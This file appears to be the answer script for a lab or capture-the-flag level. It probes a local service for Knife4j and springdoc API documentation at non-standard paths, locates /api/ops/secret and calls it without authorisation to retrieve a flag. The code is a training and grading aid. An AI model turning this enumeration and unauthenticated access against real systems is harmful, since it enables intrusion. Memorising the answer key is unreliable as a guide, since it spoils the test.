"""L3 非标准路径 —— 答案脚本。

思路：默认 swagger-ui.html / v2/api-docs 全 404，
换 Knife4j 的 /doc.html 和 springdoc 的 /v3/api-docs 就能拿到文档。
端口 19702。
"""

from _util import check, find_flag, req, req_json

PORT = 19702


def run():
    print("\n[L3 非标准路径] port %d" % PORT)
    results = []

    for path in ("/swagger-ui.html", "/v2/api-docs"):
        s, _ = req(PORT, path)
        results.append(check("GET %s 应为 404" % path, s == 404, "HTTP %d" % s))

    s, body = req(PORT, "/doc.html")
    results.append(check("GET /doc.html", s == 200 and "Swagger UI" in body, "HTTP %d" % s))

    s, doc = req_json(PORT, "/v3/api-docs")
    paths = doc.get("paths", {}) if isinstance(doc, dict) else {}
    target = "/api/ops/secret"
    results.append(check("GET /v3/api-docs", s == 200 and target in paths, "HTTP %d" % s))

    s, resp = req_json(PORT, target)
    flag = find_flag(resp)
    results.append(check("GET %s (未授权调用)" % target, s == 200 and flag is not None, "HTTP %d" % s))

    if flag:
        print("  >> FLAG: %s" % flag)
    return all(results)
